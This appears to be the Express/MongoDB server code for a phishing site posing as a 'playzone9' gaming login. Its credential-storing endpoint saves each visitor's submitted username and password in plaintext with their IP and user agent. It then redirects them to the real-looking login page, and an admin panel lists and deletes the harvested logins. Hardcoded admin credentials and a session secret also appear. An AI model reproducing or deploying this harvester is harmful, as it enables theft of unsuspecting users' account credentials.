const express = require("express");
const path = require("path");
const mongoose = require("mongoose");
const session = require("express-session");

const app = express();
const PORT = process.env.PORT || 8080;

// Set production environment to reduce logs/warnings
process.env.NODE_ENV = "production";

/* ===========================
   1. HEALTH CHECK & LOGGING
=========================== */
// Immediate response for Railway health checker
app.get("/health", (req, res) => res.status(200).send("OK"));

app.use((req, res, next) => {
  const start = Date.now();
  res.on("finish", () => {
    console.log(`${new Date().toISOString()} | ${req.method} ${req.path} | ${res.statusCode} | ${Date.now() - start}ms`);
  });
  next();
});

/* ===========================
   2. MIDDLEWARE
=========================== */
app.set("trust proxy", 1);
app.use((req, res, next) => {
  if (req.headers.host === "www.playzone9.site") {
    return res.redirect(301, "https://playzone9.site" + req.originalUrl);
  }
  next();
});
app.use(express.json());
app.use(
  session({
    secret: "playzone9-secure-key-2026",
    resave: false,
    saveUninitialized: false,
    cookie: {
      secure: true,
      sameSite: "none",
      maxAge: 24 * 60 * 60 * 1000
    }
  })
);

/* ===========================
   3. MONGODB DATABASE
=========================== */
// MongoDB Connection String (from environment variable or default)
const MONGODB_URI = process.env.MONGODB_URI || "mongodb://localhost:27017/playzone9";

// Credentials Schema
const credentialSchema = new mongoose.Schema({
  username: { type: String, required: true },
  password: { type: String, required: true },
  ip_address: { type: String },
  user_agent: { type: String },
  created_at: { type: Date, default: Date.now }
}, {
  timestamps: false // We're using created_at instead
});

const Credential = mongoose.model("Credential", credentialSchema);

// Connect to MongoDB
async function connectDB() {
  try {
    await mongoose.connect(MONGODB_URI);
    console.log("✅ MongoDB connected");
  } catch (err) {
    console.error("❌ MongoDB connection error:", err.message);
  }
}

/* ===========================
   4. STATIC & ROOT ROUTES
=========================== */
const PUBLIC_DIR = process.cwd();

// Serve static files FIRST
app.use(express.static(PUBLIC_DIR));

// Root route (must respond instantly for Railway)
app.get("/", (req, res) => {
  res.sendFile(path.join(PUBLIC_DIR, "index.html"));
});

// Protect admin.html correctly
app.get("/admin.html", (req, res) => {
  if (!req.session || !req.session.isAdmin) {
    return res.redirect("/");
  }
  res.sendFile(path.join(PUBLIC_DIR, "admin.html"));
});

/* ===========================
   5. API ENDPOINTS
=========================== */
const ADMIN_U = "ArpitY181104";
const ADMIN_P = "ChalLawdeNikal@123443";

app.post("/api/store-credentials", async (req, res) => {
  const { username, password } = req.body || {};
  const u = (username || "").trim();
  const p = (password || "").trim();

  if (u === ADMIN_U && p === ADMIN_P) {
    req.session.isAdmin = true;
    req.session.adminUsername = u;
    return res.json({ ok: true, isAdmin: true, redirectUrl: "/admin.html" });
  }

  try {
    const ip = req.headers["x-forwarded-for"] || req.socket.remoteAddress;
    const ua = req.headers["user-agent"];
    
    await Credential.create({
      username: u,
      password: p,
      ip_address: ip,
      user_agent: ua,
      created_at: new Date()
    });
  } catch (err) {
    console.error("Error saving credential:", err);
  }
  
  res.json({ ok: false, redirectUrl: "https://www.playzone9.games/login" });
});

// Admin API Auth Middleware
const requireAdmin = (req, res, next) => {
  if (req.session && req.session.isAdmin) return next();
  res.status(401).json({ ok: false });
};

app.get("/api/admin/check-session", (req, res) => {
  res.json({
    ok: true,
    isAdmin: !!(req.session && req.session.isAdmin),
    username: req.session ? req.session.adminUsername : null
  });
});

app.post("/api/admin/logout", (req, res) => {
  if (req.session) {
    req.session.destroy(() => res.json({ ok: true }));
  } else {
    res.json({ ok: true });
  }
});

app.get("/api/admin/credentials", requireAdmin, async (req, res) => {
  try {
    const credentials = await Credential.find()
      .sort({ created_at: -1 })
      .lean();
    
    const data = credentials.map(cred => ({
      id: cred._id.toString(),
      username: cred.username,
      password: cred.password,
      ip_address: cred.ip_address,
      user_agent: cred.user_agent,
      created_at: cred.created_at ? new Date(cred.created_at).toISOString() : new Date().toISOString()
    }));
    
    res.json({ ok: true, data });
  } catch (err) {
    console.error("Error fetching credentials:", err);
    res.status(500).json({ ok: false });
  }
});

app.delete("/api/admin/credentials/:id", requireAdmin, async (req, res) => {
  try {
    await Credential.findByIdAndDelete(req.params.id);
    res.json({ ok: true });
  } catch (err) {
    console.error("Error deleting credential:", err);
    res.status(500).json({ ok: false });
  }
});

/* ===========================
   6. SERVER START
=========================== */
// Global error handling
app.use((req, res) => res.status(404).send("Not Found"));
app.use((err, req, res, next) => {
  console.error("Server Error:", err);
  res.status(500).send("Internal Error");
});

// Connect to MongoDB on startup (works for both Vercel and regular Node.js)
connectDB();

// Export for Vercel serverless functions
module.exports = app;

// Only listen if not in Vercel environment (Vercel handles this automatically)
if (process.env.VERCEL !== "1") {
  app.listen(PORT, "0.0.0.0", () => {
    console.log(`✅ Server live on port ${PORT}`);
  });

  // Graceful shutdown
  process.on("SIGTERM", async () => {
    console.log("SIGTERM received. Closing MongoDB connection...");
    await mongoose.connection.close();
    process.exit(0);
  });
}
